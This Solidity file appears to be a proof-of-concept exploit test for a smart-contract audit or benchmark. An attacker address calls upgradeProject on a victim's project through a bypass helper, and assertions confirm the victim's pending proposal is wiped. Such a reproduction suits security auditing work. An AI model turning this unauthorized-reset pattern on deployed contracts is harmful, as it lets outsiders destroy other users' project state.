// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_153_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        (, bytes32 reqBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "no active proposal");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        vm.prank(attacker);
        bool ok = _bypass("attackerResetsProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "project not reset");
    }
}
